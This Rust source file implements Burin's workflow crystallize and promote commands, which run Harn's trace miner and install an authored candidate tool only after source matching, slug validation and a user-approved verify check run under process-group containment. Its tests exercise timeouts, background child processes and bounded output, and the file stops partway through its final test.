use std::path::{Component, Path, PathBuf};
use std::process::Stdio;

use anyhow::{anyhow, Context, Result};
use serde_json::{json, Value};

use crate::harn_driver::{find_harn_binary, usage_err};
use crate::mcp_config::{upsert_project_stdio_server, McpStdioServerConfig};

const RUN_CHECK_FLAG: &str = "--run-check";
const REAL_CHECK_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(15 * 60);
const REAL_CHECK_TAIL_LINES: usize = 25;
/// Maximum diagnostic bytes retained from each output stream.
const REAL_CHECK_TAIL_BYTES: usize = 16 * 1024;
/// How long to keep reading a check's output after its processes are stopped.
const REAL_CHECK_DRAIN_GRACE: std::time::Duration = std::time::Duration::from_secs(2);

fn crystallize_usage() -> Value {
    json!({
        "action": "crystallize",
        "usage": [
            "workflow crystallize --from <trace-dir> --bundle <candidate-dir> --out <workflow.harn> --report <report.json> [harn crystallize options]",
            "workflow crystallize promote <candidate-dir> [--run-check]",
        ],
        "defaults": {
            "trace_dir": ".harn-runs",
            "candidate_root": ".burin/crystallization",
        },
        "note": "Arguments after `workflow crystallize` are owned by `harn crystallize`; \
                 Burin only projects the resulting candidate bundle.",
    })
}

/// Run Harn's canonical trace miner and project its bundle manifest into the
/// shared workflow surface. Arguments are passed as argv (never through a
/// shell), and the subprocess runs from the project root.
pub(super) fn run_crystallize(project_root: &str, args: &[String]) -> Result<Value> {
    if args.first().map(String::as_str) == Some("promote") {
        return run_promote(project_root, &args[1..]);
    }
    if args.is_empty()
        || matches!(
            args.first().map(String::as_str),
            Some("help" | "--help" | "-h")
        )
    {
        return Ok(crystallize_usage());
    }

    let binary = find_harn_binary(project_root).ok_or_else(|| {
        usage_err("Harn binary not found. Run ./scripts/fetch-harn.sh or set BURIN_HARN_BINARY.")
    })?;
    let output = crate::harn_driver::run_harn_child(
        binary
            .command()
            .arg("crystallize")
            .args(args)
            .current_dir(project_root),
        None,
    )
    .with_context(|| format!("failed to run {} crystallize", binary.display()))?;
    let stdout = String::from_utf8_lossy(&output.stdout).trim().to_string();
    let stderr = String::from_utf8_lossy(&output.stderr).trim().to_string();
    if !output.status.success() {
        let detail = if stderr.is_empty() { &stdout } else { &stderr };
        return Err(anyhow!(
            "harn crystallize failed (exit {}): {}",
            output.status.code().unwrap_or(1),
            detail
        ));
    }

    let bundle_arg = flag_value(args, "--bundle");
    let report_arg = flag_value(args, "--report");
    let bundle_dir = bundle_arg
        .as_deref()
        .map(|path| project_path(project_root, path));
    let manifest = bundle_dir
        .as_ref()
        .map(|dir| read_json_file(&dir.join("candidate.json")))
        .transpose()?;
    let report = report_arg
        .as_deref()
        .map(|path| project_path(project_root, path))
        .as_ref()
        .map(|path| read_json_file(path))
        .transpose()?;

    Ok(json!({
        "action": "crystallize",
        "status": "candidate_ready",
        "harn_binary": binary.path(),
        "bundle_dir": bundle_arg,
        "manifest": manifest,
        "report": report,
        "stdout": stdout,
        "stderr": stderr,
    }))
}

fn run_promote(project_root: &str, args: &[String]) -> Result<Value> {
    let run_check = args.iter().any(|arg| arg == RUN_CHECK_FLAG);
    let positional: Vec<&String> = args.iter().filter(|arg| *arg != RUN_CHECK_FLAG).collect();
    let usage = "Usage: workflow crystallize promote <candidate-dir> [--run-check]";
    let candidate_arg = positional
        .first()
        .filter(|value| !value.trim().is_empty())
        .ok_or_else(|| usage_err(usage))?;
    if positional.len() != 1 {
        return Err(usage_err(usage));
    }
    let project = Path::new(project_root)
        .canonicalize()
        .with_context(|| format!("project root is unavailable: {project_root}"))?;
    let candidate = project_path(project_root, candidate_arg)
        .canonicalize()
        .with_context(|| format!("candidate directory is unavailable: {candidate_arg}"))?;
    if !candidate.starts_with(&project) {
        return Err(anyhow!(
            "candidate must be inside the project root: {}",
            candidate.display()
        ));
    }

    let proposal = read_json_file(&candidate.join("proposal.json"))?;
    let schema = required_string(&proposal, "schema")?;
    if schema != "harn.crystallization.authored-candidate.v1" {
        return Err(anyhow!("unsupported authored candidate schema: {schema}"));
    }
    let name = safe_slug(required_string(&proposal, "name")?)?;
    let kind = required_string(&proposal, "kind")?;
    if !matches!(kind, "harn_tool" | "harn_workflow" | "hybrid") {
        return Err(anyhow!("unsupported executable candidate kind: {kind}"));
    }
    let artifact = proposal
        .get("artifact")
        .and_then(Value::as_object)
        .ok_or_else(|| anyhow!("proposal.artifact must be an object"))?;
    let entrypoint = artifact
        .get("entrypoint")
        .and_then(Value::as_str)
        .ok_or_else(|| anyhow!("proposal.artifact.entrypoint is required"))?;
    let expected_entrypoint = if kind == "harn_workflow" {
        "workflow.harn"
    } else {
        "server.harn"
    };
    if entrypoint != expected_entrypoint {
        return Err(anyhow!(
            "{kind} candidate entrypoint must be {expected_entrypoint}"
        ));
    }
    let source = artifact
        .get("source")
        .and_then(Value::as_str)
        .ok_or_else(|| anyhow!("proposal.artifact.source is required"))?;
    let test_source = artifact
        .get("test_source")
        .and_then(Value::as_str)
        .ok_or_else(|| anyhow!("proposal.artifact.test_source is required"))?;
    let verify_command = declared_command(artifact, "verify_command")?;
    let fast_verify_command = declared_command(artifact, "fast_verify_command")?;
    let entrypoint_path = candidate.join(entrypoint);
    let test_path = candidate.join("test.harn");
    require_exact_source(&entrypoint_path, source)?;
    require_exact_source(&test_path, test_source)?;
    if let Some(command) = &verify_command {
        if !run_check {
            return Err(anyhow!(
                "not promoted: this tool's check has not run. It runs in your project, outside the \
                 sandbox and without provider credentials, as:\n{command}\nRead it, then rerun with \
                 {RUN_CHECK_FLAG} to run it and promote the tool."
            ));
        }
        run_real_check(&project, command, REAL_CHECK_TIMEOUT)?;
    }

    let binary = find_harn_binary(project_root).ok_or_else(|| {
        usage_err("Harn binary not found. Run ./scripts/fetch-harn.sh or set BURIN_HARN_BINARY.")
    })?;
    // Candidate tests are allowed to exercise their declared workspace effects.
    // Run them from a throwaway projection rather than the reviewed bundle: a
    // successful test must not make a later promotion depend on untracked test
    // residue in the source candidate.
    let gate_workspace = candidate_gate_workspace(entrypoint, source, test_source)?;
    run_harn_gate(
        &binary,
        gate_workspace.path(),
        &["check", "--strict", entrypoint, "test.harn"],
        "strict source check",
    )?;
    run_harn_gate(
        &binary,
        gate_workspace.path(),
        &["test", "test.harn"],
        "authored candidate test",
    )?;

    let burin_dir = project.join(".burin");
    std::fs::create_dir_all(&burin_dir)
        .with_context(|| format!("failed to create {}", burin_dir.display()))?;
    let capabilities_root = burin_dir.join("capabilities");
    let skills_root = burin_dir.join("skills");
    std::fs::create_dir_all(&capabilities_root)?;
    std::fs::create_dir_all(&skills_root)?;
    let capability_target = capabilities_root.join(name);
    let skill_target = skills_root.join(name);
    if capability_target.exists() || skill_target.exists() {
        return Err(anyhow!(
            "capability `{name}` is already installed; review and remove or rename it before promotion"
        ));
    }

    let transaction = burin_dir.join(format!(".promote-{name}-{}", std::process::id()));
    if transaction.exists() {
        return Err(anyhow!(
            "promotion transaction path already exists: {}",
            transaction.display()
        ));
    }
    let staged_capability = transaction.join("capability");
    let staged_skill = transaction.join("skill");
    std::fs::create_dir_all(&staged_capability)?;
    std::fs::create_dir_all(&staged_skill)?;
    std::fs::write(staged_capability.join(entrypoint), source)?;
    std::fs::write(staged_capability.join("test.harn"), test_source)?;
    let source_skill = candidate
        .join(".claude")
        .join("skills")
        .join(name)
        .join("SKILL.md");
    let skill = std::fs::read(&source_skill)
        .with_context(|| format!("candidate skill is missing: {}", source_skill.display()))?;
    std::fs::write(staged_skill.join("SKILL.md"), skill)?;
    let receipt = json!({
        "schema": "burin.crystallization.promotion-receipt.v1",
        "proposalId": proposal.get("id"),
        "name": name,
        "kind": kind,
        "evidenceIds": proposal.get("evidence_ids"),
        "curatorSessionId": proposal.get("curator_session_id"),
        "entrypoint": entrypoint,
        "toolNames": artifact.get("tool_names"),
        "harnBinary": binary.path(),
        "gates": {
            "strictCheck": "passed",
            "authoredTest": "passed",
            "realCheck": if verify_command.is_some() { "passed" } else { "not_declared" },
        },
        // The project's learned verifier: session seeding prefers it over the
        // scanner's runner, and `verify` runs it (learned-verifier.harn).
        "verifyCommand": verify_command,
        // The quick check to run while working; the full verifier stays the
        // check a session must pass before finishing.
        "fastVerifyCommand": fast_verify_command,
    });
    std::fs::write(
        staged_capability.join("receipt.json"),
        serde_json::to_vec_pretty(&receipt)?,
    )?;

    std::fs::rename(&staged_capability, &capability_target)?;
    if let Err(error) = std::fs::rename(&staged_skill, &skill_target) {
        let _ = std::fs::remove_dir_all(&capability_target);
        let _ = std::fs::remove_dir_all(&transaction);
        return Err(error).context("failed to activate candidate skill");
    }
    let _ = std::fs::remove_dir(&transaction);

    let mut mcp_path = None;
    if matches!(kind, "harn_tool" | "hybrid") {
        let relative_entrypoint = Path::new(".burin")
            .join("capabilities")
            .join(name)
            .join(entrypoint);
        let config =
            crystallized_mcp_config(name, &binary, binary.launch_env(), &relative_entrypoint);
        match upsert_project_stdio_server(project_root, &config) {
            Ok(path) => mcp_path = Some(path),
            Err(error) => {
                let _ = std::fs::remove_dir_all(&capability_target);
                let _ = std::fs::remove_dir_all(&skill_target);
                return Err(anyhow!("failed to activate MCP catalog entry: {error}"));
            }
        }
    }

    Ok(json!({
        "action": "crystallize_promote",
        "status": "active",
        "name": name,
        "kind": kind,
        "capabilityDir": capability_target,
        "skillDir": skill_target,
        "mcpConfig": mcp_path,
        "receipt": receipt,
    }))
}

fn crystallized_mcp_config(
    name: &str,
    harn_binary: &Path,
    launch_env: Option<(&str, &Path)>,
    entrypoint: &Path,
) -> McpStdioServerConfig {
    McpStdioServerConfig {
        name: format!("crystallized-{name}"),
        command: harn_binary.to_string_lossy().into_owned(),
        args: vec![
            "serve".to_string(),
            "mcp".to_string(),
            "--surface".to_string(),
            "script".to_string(),
            entrypoint.to_string_lossy().into_owned(),
        ],
        env: launch_env
            .map(|(name, value)| (name.to_string(), value.to_string_lossy().into_owned()))
            .into_iter()
            .collect(),
    }
}

/// One of the candidate's optional check commands (`verify_command`, the full
/// learned verifier, or `fast_verify_command`, the quick in-progress check),
/// as the shell form of what its tool runs. One line, so a session runs
/// exactly the reviewed text.
fn declared_command(
    artifact: &serde_json::Map<String, Value>,
    field: &str,
) -> Result<Option<String>> {
    let Some(value) = artifact.get(field) else {
        return Ok(None);
    };
    let command = value
        .as_str()
        .filter(|command| !command.trim().is_empty())
        .ok_or_else(|| anyhow!("proposal.artifact.{field} must be a non-empty string"))?;
    if command.chars().any(char::is_control) || command.len() > 1000 {
        return Err(anyhow!(
            "proposal.artifact.{field} must be one line of at most 1000 bytes"
        ));
    }
    Ok(Some(command.to_string()))
}

fn required_string<'a>(value: &'a Value, key: &str) -> Result<&'a str> {
    value
        .get(key)
        .and_then(Value::as_str)
        .filter(|value| !value.trim().is_empty())
        .ok_or_else(|| anyhow!("proposal.{key} is required"))
}

fn safe_slug(value: &str) -> Result<&str> {
    let path = Path::new(value);
    let safe = !value.is_empty()
        && value
            .chars()
            .all(|ch| ch.is_ascii_lowercase() || ch.is_ascii_digit() || ch == '-')
        && path
            .components()
            .all(|component| matches!(component, Component::Normal(_)));
    if safe {
        Ok(value)
    } else {
        Err(anyhow!("proposal.name must be a lowercase slug: {value}"))
    }
}

fn require_exact_source(path: &Path, expected: &str) -> Result<()> {
    let actual = std::fs::read_to_string(path)
        .with_context(|| format!("candidate source is missing: {}", path.display()))?;
    if actual != expected {
        return Err(anyhow!(
            "candidate source diverges from proposal manifest: {}",
            path.display()
        ));
    }
    Ok(())
}

/// Materialize the two-file authored-candidate contract in a disposable
/// workspace. The candidate bundle remains immutable while its test suite
/// creates representative repository files, and `TempDir` removes every
/// derived artifact after the promotion gate returns.
fn candidate_gate_workspace(
    entrypoint: &str,
    source: &str,
    test_source: &str,
) -> Result<tempfile::TempDir> {
    let workspace = tempfile::Builder::new()
        .prefix("burin-crystallization-gate-")
        .tempdir()
        .context("create isolated authored-candidate gate workspace")?;
    std::fs::write(workspace.path().join(entrypoint), source)
        .context("materialize authored candidate source for promotion gate")?;
    std::fs::write(workspace.path().join("test.harn"), test_source)
        .context("materialize authored candidate test for promotion gate")?;
    Ok(workspace)
}

fn run_harn_gate(
    binary: &crate::harn_driver::HarnBinary,
    cwd: &Path,
    args: &[&str],
    label: &str,
) -> Result<()> {
    let output =
        crate::harn_driver::run_harn_child(binary.command().args(args).current_dir(cwd), None)
            .with_context(|| format!("failed to run Harn {label}"))?;
    if output.status.success() {
        return Ok(());
    }
    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    let detail = if stderr.trim().is_empty() {
        stdout.trim()
    } else {
        stderr.trim()
    };
    Err(anyhow!("Harn {label} failed: {detail}"))
}

/// Run the check the tool will run, in the project, before it can go active.
/// The authored tests only exercise a stub, so this is the one gate that can
/// see a command that does not work here. The person approved this exact text
/// with `--run-check`. A check can start its own children, so it gets its own
/// process group or Windows Job Object. Whether the shell finishes, fails, or
/// overruns, its remaining processes are stopped before promotion goes on, and reading
/// its output is bounded: a child that escaped the group (`setsid`) and still
/// holds the pipes cannot hang promotion.
fn run_real_check(project: &Path, command: &str, timeout: std::time::Duration) -> Result<()> {
    let mut shell = crate::worktree_lifecycle::shell_command(command);
    shell
        .current_dir(project)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    #[cfg(unix)]
    std::os::unix::process::CommandExt::process_group(&mut shell, 0);
    #[cfg(windows)]
    let mut child = process_wrap::std::CommandWrap::from(shell)
        .wrap(process_wrap::std::JobObject)
        .spawn()
        .with_context(|| format!("failed to run the tool's check `{command}`"))?;
    #[cfg(not(windows))]
    let mut child = shell
        .spawn()
        .with_context(|| format!("failed to run the tool's check `{command}`"))?;
    #[cfg(windows)]
    let stdout = drain_check_output(child.stdout().take());
    #[cfg(windows)]
    let stderr = drain_check_output(child.stderr().take());
    #[cfg(not(windows))]
    let stdout = drain_check_output(child.stdout.take());
    #[cfg(not(windows))]
    let stderr = drain_check_output(child.stderr.take());
    let deadline = std::time::Instant::now() + timeout;
    let status = loop {
        if let Some(status) = child.try_wait()? {
            break Some(status);
        }
        if std::time::Instant::now() >= deadline {
            break None;
        }
        std::thread::sleep(std::time::Duration::from_millis(25));
    };
    // The shell is gone; stop whatever it left running before reading its
    // output, or a background child holding the pipes keeps the reads open.
    #[cfg(windows)]
    {
        child
            .start_kill()
            .context("failed to stop the tool check's process tree")?;
        // SAFETY: wait only on the native shell; the wrapper retains the job
        // handle and owns the descendant tree until output has been drained.
        unsafe { child.try_inner_child_mut() }
            .ok_or_else(|| anyhow!("the tool check has no native shell process"))?
            .wait()
            .context("failed to wait for the tool check's shell")?;
    }
    #[cfg(not(windows))]
    {
        stop_check_tree(child.id());
        if status.is_none() {
            let _ = child.kill();
            let _ = child.wait();
        }
    }
    let output = [stdout, stderr].map(|drain| join_drain_bounded(drain, REAL_CHECK_DRAIN_GRACE));
    if output.iter().any(Option::is_none) {
        return Err(anyhow!(
            "not promoted: the tool check's output could not be fully read after stopping its process tree"
        ));
    }
    let Some(status) = status else {
        return Err(anyhow!(
            "not promoted: the tool's check `{command}` did not finish within {}s",
            timeout.as_secs()
        ));
    };
    if status.success() {
        return Ok(());
    }
    let [stdout, stderr] = output;
    let combined = format!(
        "{}\n{}",
        String::from_utf8_lossy(&stdout.unwrap_or_default()),
        String::from_utf8_lossy(&stderr.unwrap_or_default())
    );
    let lines: Vec<&str> = combined.trim().lines().collect();
    let tail = lines[lines.len().saturating_sub(REAL_CHECK_TAIL_LINES)..].join("\n");
    Err(anyhow!(
        "not promoted: the tool's check `{command}` failed here (exit {}):\n{tail}",
        status.code().unwrap_or(1),
    ))
}

/// Stop every process the check's shell started. On Unix the shell led its own
/// group; its id stays reserved as that group's id while any member lives, so
/// this reaches only the check's processes even after the shell was reaped,
/// and an empty group is a harmless `ESRCH`.
#[cfg(unix)]
fn stop_check_tree(shell_pid: u32) {
    // SAFETY: the negative pid names only the group the check's shell leads.
    unsafe {
        libc::kill(-(shell_pid as i32), libc::SIGKILL);
    }
}

#[cfg(not(any(unix, windows)))]
fn stop_check_tree(_shell_pid: u32) {}

/// Keep draining even noisy checks, retaining only the end of each stream.
fn drain_check_output(
    pipe: Option<impl std::io::Read + Send + 'static>,
) -> std::thread::JoinHandle<std::io::Result<Vec<u8>>> {
    std::thread::spawn(move || {
        let mut tail = std::collections::VecDeque::with_capacity(REAL_CHECK_TAIL_BYTES);
        let Some(mut pipe) = pipe else {
            return Err(std::io::Error::other("tool check output pipe is missing"));
        };
        let mut buffer = [0_u8; 4096];
        loop {
            let count = match pipe.read(&mut buffer) {
                Ok(0) => break,
                Ok(count) => count,
                Err(error) if error.kind() == std::io::ErrorKind::Interrupted => continue,
                Err(error) => return Err(error),
            };
            let excess = (tail.len() + count).saturating_sub(REAL_CHECK_TAIL_BYTES);
            tail.drain(..excess);
            tail.extend(&buffer[..count]);
        }
        Ok(tail.into())
    })
}

/// Wait up to `grace` for a pipe reader to reach end of file. `None` means
/// the reader did not finish or failed; unmeasured output blocks promotion.
fn join_drain_bounded(
    drain: std::thread::JoinHandle<std::io::Result<Vec<u8>>>,
    grace: std::time::Duration,
) -> Option<Vec<u8>> {
    let deadline = std::time::Instant::now() + grace;
    while !drain.is_finished() {
        if std::time::Instant::now() >= deadline {
            return None;
        }
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    drain.join().ok()?.ok()
}

fn flag_value(args: &[String], flag: &str) -> Option<String> {
    for (index, arg) in args.iter().enumerate() {
        if arg == flag {
            return args.get(index + 1).cloned();
        }
        if let Some(value) = arg.strip_prefix(&format!("{flag}=")) {
            return Some(value.to_string());
        }
    }
    None
}

fn project_path(project_root: &str, path: &str) -> PathBuf {
    let path = PathBuf::from(path);
    if path.is_absolute() {
        path
    } else {
        Path::new(project_root).join(path)
    }
}

fn read_json_file(path: &Path) -> Result<Value> {
    let bytes = std::fs::read(path)
        .with_context(|| format!("crystallization artifact missing: {}", path.display()))?;
    serde_json::from_slice(&bytes)
        .with_context(|| format!("invalid crystallization artifact: {}", path.display()))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn args(raw: &[&str]) -> Vec<String> {
        raw.iter().map(|arg| arg.to_string()).collect()
    }

    #[test]
    fn help_exposes_harn_owned_defaults_without_resolving_a_binary() {
        let value = run_crystallize("/definitely/missing", &[]).expect("help");
        assert_eq!(value["defaults"]["trace_dir"], ".harn-runs");
        assert!(value["usage"]
            .as_array()
            .unwrap()
            .iter()
            .any(|line| line.as_str().unwrap().contains("--bundle")));
        assert!(value["usage"]
            .as_array()
            .unwrap()
            .iter()
            .any(|line| line.as_str().unwrap().contains("promote")));
    }

    #[test]
    fn flag_values_accept_split_and_equals_forms() {
        assert_eq!(
            flag_value(&args(&["--bundle", ".burin/a"]), "--bundle").as_deref(),
            Some(".burin/a")
        );
        assert_eq!(
            flag_value(&args(&["--bundle=.burin/b"]), "--bundle").as_deref(),
            Some(".burin/b")
        );
    }

    #[test]
    fn artifact_projection_rejects_invalid_json() {
        let temp = tempfile::tempdir().expect("tempdir");
        let path = temp.path().join("candidate.json");
        std::fs::write(&path, b"not json").expect("write malformed candidate");
        let error = read_json_file(&path).expect_err("invalid candidate");
        assert!(error
            .to_string()
            .contains("invalid crystallization artifact"));
    }

    #[cfg(unix)]
    fn promote_with_check(root: &Path, command: &str, flags: &[&str]) -> String {
        let candidate = root.join(".burin/crystallization/candidate-one");
        std::fs::create_dir_all(&candidate).expect("candidate dir");
        std::fs::write(candidate.join("server.harn"), "source").expect("server");
        std::fs::write(candidate.join("test.harn"), "test").expect("test");
        let proposal = json!({
            "schema": "harn.crystallization.authored-candidate.v1",
            "name": "verify-package",
            "kind": "harn_tool",
            "artifact": {
                "entrypoint": "server.harn",
                "source": "source",
                "test_source": "test",
                "verify_command": command,
            }
        });
        std::fs::write(
            candidate.join("proposal.json"),
            serde_json::to_vec(&proposal).unwrap(),
        )
        .expect("proposal");
        let mut args = vec![".burin/crystallization/candidate-one".to_string()];
        args.extend(flags.iter().map(|flag| flag.to_string()));
        let error = run_promote(root.to_str().unwrap(), &args).expect_err("this check must block");
        assert!(!root.join(".burin/capabilities").exists(), "nothing active");
        error.to_string()
    }

    #[cfg(unix)]
    #[test]
    fn promotion_shows_a_check_before_running_it_and_a_failing_check_blocks() {
        let temp = tempfile::tempdir().expect("tempdir");
        let command = "touch ran; echo no such target; exit 3";

        let text = promote_with_check(temp.path(), command, &[]);
        assert!(text.contains(command), "{text}");
        assert!(text.contains(RUN_CHECK_FLAG), "{text}");
        assert!(
            !temp.path().join("ran").exists(),
            "not run without approval"
        );

        let text = promote_with_check(temp.path(), command, &[RUN_CHECK_FLAG]);
        assert!(temp.path().join("ran").exists(), "runs in the project");
        assert!(text.contains("exit 3"), "{text}");
        assert!(text.contains("no such target"), "{text}");
    }

    #[cfg(unix)]
    #[test]
    fn a_check_that_overruns_is_stopped_with_its_children() {
        let temp = tempfile::tempdir().expect("tempdir");
        let error = run_real_check(
            temp.path(),
            "sleep 60 & echo $! > child; wait",
            std::time::Duration::from_millis(500),
        )
        .expect_err("an overrun must block");
        assert!(error.to_string().contains("did not finish"), "{error}");
        let pid: i32 = std::fs::read_to_string(temp.path().join("child"))
            .expect("child pid")
            .trim()
            .parse()
            .expect("pid");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        // SAFETY: signal 0 only asks whether the process still exists.
        while unsafe { libc::kill(pid, 0) } == 0 {
            assert!(std::time::Instant::now() < deadline, "child {pid} survived");
            std::thread::sleep(std::time::Duration::from_millis(25));
        }
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn a_successful_check_with_an_escaped_output_holder_cannot_promote() {
        let temp = tempfile::tempdir().expect("tempdir");
        let result = run_real_check(
            temp.path(),
            "setsid sh -c 'echo $$ > escaped; sleep 60' & while [ ! -f escaped ]; do sleep 0.02; done",
            std::time::Duration::from_secs(10),
        );
        let pid: i32 = std::fs::read_to_string(temp.path().join("escaped"))
            .expect("escaped process started")
            .trim()
            .parse()
            .expect("escaped process id");
        // SAFETY: the fixture created this process group with setsid.
        unsafe { libc::kill(-pid, libc::SIGKILL) };
        let error = result.expect_err("an open output pipe must prevent promotion");
        assert!(
            error.to_string().contains("output could not be fully read"),
            "{error}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn a_noisy_failed_check_retains_only_bounded_diagnostic_output() {
        let temp = tempfile::tempdir().expect("tempdir");
        let error = run_real_check(
            temp.path(),
            "head -c 2097152 /dev/zero | tr '\\0' x; printf '\\nlast diagnostic\\n' >&2; exit 3",
            std::time::Duration::from_secs(30),
        )
        .expect_err("the failed check must block promotion")
        .to_string();
        assert!(error.contains("last diagnostic"), "{error}");
        assert!(error.contains("exit 3"), "{error}");
        assert!(error.len() < REAL_CHECK_TAIL_BYTES * 2 + 1024);
    }

    #[test]
    fn a_missing_check_output_pipe_is_not_treated_as_measured() {
        let drain = drain_check_output(None::<std::io::Empty>);
        assert!(drain.join().expect("reader thread").is_err());
    }

    #[cfg(unix)]
    #[test]
    fn a_failing_check_that_leaves_a_child_reports_promptly_and_stops_it() {
        use std::os::unix::fs::OpenOptionsExt;
        let temp = tempfile::tempdir().expect("tempdir");
        // The check's background child holds the output pipe and can finish
        // only once the test opens `gate` for writing, which it does only
        // after `release`. A caller that waits for the child never returns.
        let gate = temp.path().join("gate");
        let gate_c = std::ffi::CString::new(gate.to_str().unwrap()).unwrap();
        // SAFETY: a valid NUL-terminated path; mkfifo only creates the node.
        assert_eq!(unsafe { libc::mkfifo(gate_c.as_ptr(), 0o600) }, 0, "mkfifo");
        let child_work = crate::test_gate::BlockedWork::new();
        let worker = std::sync::Arc::clone(&child_work);
        let opener = std::thread::spawn(move || {
            worker.enter_and_block();
            // Non-blocking: with no reader left this fails instead of parking.
            std::fs::OpenOptions::new()
                .write(true)
                .custom_flags(libc::O_NONBLOCK)
                .open(&gate)
                .is_ok()
        });
        child_work.await_entry();

        let error = run_real_check(
            temp.path(),
            "(cat gate; echo done > finished) & echo $! > child; echo left running; exit 1",
            std::time::Duration::from_secs(60),
        )
        .expect_err("a failing check must block");
        child_work.assert_unfinished("a failing check must not wait for its background child");
        let text = error.to_string();
        assert!(text.contains("exit 1"), "{text}");
        assert!(text.contains("left running"), "{text}");
        let pid: i32 = std::fs::read_to_string(temp.path().join("child"))
            .expect("child pid")
            .trim()
            .parse()
            .expect("pid");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        // SAFETY: signal 0 only asks whether the process still exists.
        while unsafe { libc::kill(pid, 0) } == 0 {
            assert!(std::time::Instant::now() < deadline, "child {pid} survived");
            std::thread::sleep(std::time::Duration::from_millis(25));
        }
        child_work.release();
        let reader_left = opener.join().expect("gate opener");
        assert!(!reader_left, "the child was still reading the gate");
        assert!(
            !temp.path().join("finished").exists(),
            "the background child ran to completion instead of being stopped"
        );
    }

    #[cfg(windows)]
    fn windows_check_stops_background_child(exit_code: u32) {
        use windows_sys::Win32::Foundation::{
            CloseHandle, GetLastError, ERROR_INVALID_PARAMETER, WAIT_OBJECT_0,
        };
        use windows_sys::Win32::System::Threading::{
            OpenProcess, WaitForSingleObject, PROCESS_SYNCHRONIZE,
        };

        let temp = tempfile::tempdir().expect("tempdir");
        let script = temp.path().join("child.ps1");
        std::fs::write(
            &script,
            "$PID | Set-Content -Encoding ascii child.pid; while (-not (Test-Path release)) { Start-Sleep -Milliseconds 25 }; Set-Content finished yes",
        ).expect("child script");
        let parent = temp.path().join("parent.ps1");
        std::fs::write(
            &parent,
            format!(
                "$args = @('-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', 'child.ps1')\nStart-Process powershell.exe -ArgumentList $args -NoNewWindow -PassThru | Out-Null\n$deadline = (Get-Date).AddSeconds(20)\nwhile (-not (Test-Path child.pid) -and (Get-Date) -lt $deadline) {{ Start-Sleep -Milliseconds 50 }}\nif (-not (Test-Path child.pid)) {{ exit 86 }}\nexit {exit_code}\n"
            ),
        ).expect("parent script");
        // The shell does not exit until the child has written its PID. The
        // child cannot finish its work until the test releases it after the
        // check returns, making a surviving child observable without a race.
        let command =
            "powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -File parent.ps1";
        let result = run_real_check(temp.path(), command, std::time::Duration::from_secs(30));
        if exit_code == 0 {
            result.expect("successful check");
        } else {
            let error = result.expect_err("failed check").to_string();
            assert!(error.contains("exit 7"), "{error}");
        }
        let pid: u32 = std::fs::read_to_string(temp.path().join("child.pid"))
            .expect("child started")
            .trim()
            .parse()
            .expect("child pid");
        // A missing process is terminal; every other open error is unmeasured.
        // SAFETY: the handle is only waited on and closed when non-null.
        unsafe {
            let handle = OpenProcess(PROCESS_SYNCHRONIZE, 0, pid);
            if handle.is_null() {
                assert_eq!(
                    GetLastError(),
                    ERROR_INVALID_PARAMETER,
                    "child state is unmeasured"
                );
            } else {
                let state = WaitForSingleObject(handle, 5_000);
                CloseHandle(handle);
                assert_eq!(state, WAIT_OBJECT_0, "child survived the check");
            }
        }
        std::fs::write(temp.path().join("release"), "go").expect("release child");
        assert!(
            !temp.path().join("finished").exists(),
            "child ran after the check"
        );
    }

    #[cfg(windows)]
    #[test]
    fn windows_check_stops_background_child_after_success() {
        windows_check_stops_background_child(0);
    }

    #[cfg(windows)]
    #[test]
    fn windows_check_stops_background_child_after_failure() {
        windows_check_stops_background_child(7);
    }

    #[test]
    fn authored_candidate_names_are_single_safe_slugs() {
        assert_eq!(safe_slug("verify-package").unwrap(), "verify-package");
        assert!(safe_slug("VerifyPackage").is_err());
        assert!(safe_slug("../escape").is_err());
        assert!(safe_slug("two/parts").is_err());
    }

    #[test]
    fn promoted_tools_select_the_declared_script_registry_surface() {
        let config = crystallized_mcp_config(
            "add-glyph-entity",
            Path::new("/opt/burin/bin/harn"),
            None,
            Path::new(".burin/capabilities/add-glyph-entity/server.harn"),
        );
        assert_eq!(config.name, "crystallized-add-glyph-entity");
        assert_eq!(config.command, "/opt/burin/bin/harn");
        assert_eq!(
            config.args,
            vec![
                "serve",
                "mcp",
                "--surface",
                "script",
                ".burin/capabilities/add-glyph-entity/server.harn",
            ]
        );
    }

    #[test]
    fn authored_candidate_gate_workspace_is_disposable_and_detached() {
        let root = {
            let workspace = candidate_gate_workspace(
                "server.harn",
                "pub fn tool() -> string { return \"ok\" }\n",
                "import { tool } from \"./server\"\n",
            )
            .expect("gate workspace");
            assert_eq!(
                std::fs::read_to_string(workspace.path().join("server.harn")).unwrap(),
                "pub fn tool() -> string { return \"ok\" }\n"
            );
            assert_eq!(
                std::fs::read_to_string(workspace.path().join("test.harn")).unwrap(),
                "import { tool } from \"./server\"\n"
            );
            std::fs::write(workspace.path().join("workspace-effect"), "created")
                .expect("write isolated effect");
            assert!(workspace.path().join("workspace-effect").exists());
            workspace.path().to_path_buf()
        };
        assert!(!root.exists(), "the temporary gate workspace is removed");
    }

    #[test]
    fn promotion_rejects_source_that_diverges_from_agent_manifest() {
        let temp = tempfile::tempdir().expect("tempdir");
        let candidate = temp.path().join(".burin/crystallization/candidate-one");
        std::fs::create_dir_all(&candidate).expect("candidate dir");
        std::fs::write(candidate.join("server.harn"), "tampered").expect("server");
        std::fs::write(candidate.join("test.harn"), "expected test").expect("test");
        let proposal = json!({
            "schema": "harn.crystallization.authored-candidate.v1",
            "id": "candidate-one",
            "name": "verify-package",
            "kind": "harn_tool",
            "artifact": {
                "entrypoint": "server.harn",
                "tool_names": ["verify_package"],
                "source": "expected source",
                "test_source": "expected test",
            }
        });
        std::fs::write(
            candidate.join("proposal.json"),
            serde_json::to_vec(&proposal).unwrap(),
        )
        .expect("proposal");

        let error = run_promote(
            temp.path().to_str().unwrap(),
            &[".burin/crystallization/candidate-one".to_string()],
        )
        .expect_err("tampered source must fail before activation");
